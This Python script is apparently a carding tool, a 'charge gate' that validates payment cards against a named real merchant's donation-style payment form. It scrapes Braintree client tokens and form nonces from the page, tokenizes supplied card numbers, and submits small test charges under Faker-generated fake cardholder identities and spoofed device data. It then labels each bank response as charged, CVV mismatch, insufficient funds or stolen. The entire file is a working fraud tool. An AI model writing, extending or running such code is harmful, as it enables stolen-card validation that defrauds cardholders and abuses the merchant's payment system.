"""
Direct Braintree Charge Gate
Uses Bell Alliance merchant (verified working) with proper token extraction
"""

import requests
import re
import json
import random
import base64
from typing import Tuple, Optional
from faker import Faker
from user_agent import generate_user_agent
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

MERCHANT_URL = "https://bellalliance.ca"


def _generate_session_id() -> str:
    chars = '0123456789abcdef'
    return f"{''.join(random.choice(chars) for _ in range(8))}-{''.join(random.choice(chars) for _ in range(4))}-{''.join(random.choice(chars) for _ in range(4))}-{''.join(random.choice(chars) for _ in range(4))}-{''.join(random.choice(chars) for _ in range(12))}"


def _extract_form_data(session: requests.Session, ua: str) -> Tuple[Optional[dict], Optional[str]]:
    """
    Extract form data from Bell Alliance - copies exact working logic
    Returns (form_data_dict, error_msg)
    """
    url = f"{MERCHANT_URL}/payments/general/"
    
    headers = {
        'User-Agent': ua,
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        'Accept-Language': 'en-US,en;q=0.9',
        'Cache-Control': 'no-cache',
    }
    
    try:
        response = session.get(url, headers=headers, timeout=30, verify=False)
        
        if response.status_code != 200:
            return None, f"Page error {response.status_code}"
        
        html = response.text
        form_data = {}
        
        # Extract form fields
        nonce_match = re.search(r'name="frm_action"\s+value="([^"]+)"', html)
        if nonce_match:
            form_data['frm_action'] = nonce_match.group(1)
        
        state_match = re.search(r'name="frm_state"\s+type="hidden"\s+value="([^"]+)"', html)
        if state_match:
            form_data['frm_state'] = state_match.group(1)
        
        nonce_field = re.search(r'name="_wpnonce"\s+value="([^"]+)"', html)
        if nonce_field:
            form_data['_wpnonce'] = nonce_field.group(1)
        
        form_id = re.search(r'name="form_id"\s+value="([^"]+)"', html)
        if form_id:
            form_data['form_id'] = form_id.group(1)
        
        # Extract Braintree auth token - look for base64 encoded JSON
        token_pattern = r'["=]([A-Za-z0-9+/_=-]{200,})'
        token_matches = re.findall(token_pattern, html)
        
        for token in token_matches:
            try:
                decoded = base64.b64decode(token).decode('utf-8')
                data = json.loads(decoded)
                if 'authorizationFingerprint' in data:
                    form_data['braintree_auth'] = data['authorizationFingerprint']
                    break
            except:
                continue
        
        if 'braintree_auth' not in form_data:
            # Try alternate patterns
            auth_patterns = [
                r'var\s+wc_braintree_client_token\s*=\s*["\']([A-Za-z0-9+/=]+)["\']',
                r'data-client-token="([A-Za-z0-9+/=]+)"',
                r'"client_token"\s*:\s*"([A-Za-z0-9+/=]+)"',
            ]
            
            for pattern in auth_patterns:
                match = re.search(pattern, html, re.IGNORECASE)
                if match:
                    try:
                        token = match.group(1)
                        decoded = base64.b64decode(token).decode('utf-8')
                        data = json.loads(decoded)
                        if 'authorizationFingerprint' in data:
                            form_data['braintree_auth'] = data['authorizationFingerprint']
                            break
                    except:
                        continue
        
        if 'braintree_auth' not in form_data:
            return None, "No Braintree auth found"
        
        return form_data, None
        
    except Exception as e:
        return None, str(e)[:50]


def _tokenize_card(session: requests.Session, auth: str, ua: str,
                    card_num: str, card_mon: str, card_yer: str, card_cvc: str,
                    cardholder_name: str) -> Tuple[Optional[str], Optional[str]]:
    """
    Tokenize card via Braintree GraphQL API
    Returns (token, error_msg)
    """
    url = "https://payments.braintree-api.com/graphql"
    
    full_year = f"20{card_yer}" if len(card_yer) == 2 else card_yer
    session_id = _generate_session_id()
    
    payload = {
        "clientSdkMetadata": {
            "source": "client",
            "integration": "dropin",
            "sessionId": session_id
        },
        "query": "mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) { tokenizeCreditCard(input: $input) { token creditCard { bin brandCode last4 cardholderName expirationMonth expirationYear binData { prepaid healthcare debit durbinRegulated commercial payroll issuingBank countryOfIssuance productId } } } }",
        "variables": {
            "input": {
                "creditCard": {
                    "number": card_num,
                    "expirationMonth": card_mon,
                    "expirationYear": full_year,
                    "cvv": card_cvc,
                    "cardholderName": cardholder_name
                },
                "options": {
                    "validate": False
                }
            }
        },
        "operationName": "TokenizeCreditCard"
    }
    
    headers = {
        'User-Agent': ua,
        'Content-Type': 'application/json',
        'Accept': '*/*',
        'Authorization': f'Bearer {auth}',
        'Braintree-Version': '2018-05-10',
        'Origin': 'https://assets.braintreegateway.com',
        'Referer': 'https://assets.braintreegateway.com/',
    }
    
    try:
        response = session.post(url, json=payload, headers=headers, timeout=30, verify=False)
        
        if response.status_code == 401:
            return None, "Auth expired"
        
        if response.status_code >= 400:
            return None, f"API error {response.status_code}"
        
        data = response.json()
        
        if 'errors' in data and data['errors']:
            error_msg = data['errors'][0].get('message', 'Unknown error')
            return None, error_msg
        
        token = data.get('data', {}).get('tokenizeCreditCard', {}).get('token')
        if token:
            return token, None
        
        return None, "No token"
        
    except Exception as e:
        return None, str(e)[:30]


def _submit_payment(session: requests.Session, ua: str, form_data: dict, 
                     payment_nonce: str, faker_data: dict, amount: str) -> str:
    """
    Submit payment to Bell Alliance form - THIS REACHES THE BANK
    """
    url = f"{MERCHANT_URL}/payments/general/"
    
    payload = {
        'item_meta[1]': f"INV-{random.randint(10000, 99999)}",
        'item_meta[2]': amount,
        'item_meta[3]': '',
        'item_meta[4]': 'General Payment',
        'item_meta[5]': faker_data['first_name'],
        'item_meta[6]': faker_data['last_name'],
        'item_meta[7]': '',
        'item_meta[8]': faker_data['email'],
        'item_meta[9]': faker_data['phone'],
        'item_meta[10]': faker_data['address'],
        'item_meta[11]': '',
        'item_meta[12]': faker_data['city'],
        'item_meta[13]': faker_data['postal'],
        'item_meta[14]': 'Ontario',
        'item_meta[15]': 'Canada',
        'frm_braintree_nonce': payment_nonce,
        'frm_braintree_device_data': json.dumps({
            "device_session_id": _generate_session_id(),
            "fraud_merchant_id": None,
            "correlation_id": _generate_session_id()
        }),
    }
    
    # Add form tokens
    for key, value in form_data.items():
        if key != 'braintree_auth':
            payload[key] = value
    
    headers = {
        'User-Agent': ua,
        'Accept': 'application/json, text/javascript, */*; q=0.01',
        'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
        'Origin': MERCHANT_URL,
        'Referer': url,
        'X-Requested-With': 'XMLHttpRequest',
    }
    
    try:
        response = session.post(url, data=payload, headers=headers, timeout=45, verify=False)
        text = response.text.lower()
        
        if 'thank' in text or 'success' in text or 'approved' in text:
            return f"CHARGED ${amount} ✅ [BellAlliance/Braintree]"
        
        # Bank decline reasons
        if 'insufficient' in text or 'funds' in text:
            return "DECLINED - Insufficient Funds"
        if 'cvv' in text or 'cvc' in text or 'security code' in text:
            return "CCN"
        if 'expired' in text:
            return "DECLINED - Card Expired"
        if 'do not honor' in text or 'do_not_honor' in text:
            return "DECLINED - Do Not Honor"
        if 'lost' in text or 'stolen' in text:
            return "DECLINED - Lost/Stolen Card"
        if 'fraud' in text:
            return "DECLINED - Fraud"
        if 'decline' in text:
            return "DECLINED - Bank Declined"
        if 'invalid' in text:
            return "DECLINED - Invalid Card"
        
        return "DECLINED - Unknown Response"
        
    except Exception as e:
        return f"DECLINED - {str(e)[:30]}"


def check(card_num: str, card_mon: str, card_yer: str, card_cvc: str, amount: str = "dollar") -> str:
    """
    Real charge check via Braintree merchant
    """
    if len(card_yer) == 4:
        card_yer = card_yer[2:]
    
    # Determine amount
    charge_amount = "1.00"
    if amount == "cent":
        charge_amount = "0.01"
    elif amount == "fifty":
        charge_amount = "0.50"
    
    session = requests.Session()
    ua = generate_user_agent()
    fake = Faker('en_CA')
    
    faker_data = {
        'first_name': fake.first_name(),
        'last_name': fake.last_name(),
        'email': fake.email(),
        'phone': fake.phone_number()[:12],
        'address': fake.street_address(),
        'city': fake.city(),
        'postal': fake.postcode(),
    }
    cardholder = f"{faker_data['first_name']} {faker_data['last_name']}"
    
    # Extract form data and auth token
    form_data, error = _extract_form_data(session, ua)
    if not form_data:
        return f"DECLINED - {error}"
    
    auth = form_data.get('braintree_auth')
    if not auth:
        return "DECLINED - No auth token"
    
    # Tokenize card
    nonce, token_error = _tokenize_card(session, auth, ua, 
                                         card_num, card_mon, card_yer, card_cvc, 
                                         cardholder)
    if not nonce:
        if 'cvv' in str(token_error).lower() or 'cvc' in str(token_error).lower():
            return "CCN"
        return f"DECLINED - {token_error}"
    
    # Submit payment
    result = _submit_payment(session, ua, form_data, nonce, faker_data, charge_amount)
    
    return result


def check_cent(card_num: str, card_mon: str, card_yer: str, card_cvc: str) -> str:
    return check(card_num, card_mon, card_yer, card_cvc, "cent")


def check_fifty(card_num: str, card_mon: str, card_yer: str, card_cvc: str) -> str:
    return check(card_num, card_mon, card_yer, card_cvc, "fifty")


def check_dollar(card_num: str, card_mon: str, card_yer: str, card_cvc: str) -> str:
    return check(card_num, card_mon, card_yer, card_cvc, "dollar")


if __name__ == "__main__":
    import sys
    if len(sys.argv) >= 5:
        result = check(sys.argv[1], sys.argv[2], sys.argv[3], sys.argv[4])
        print(result)
    else:
        print("Usage: python bt_direct_charge.py <card_num> <month> <year> <cvv>")
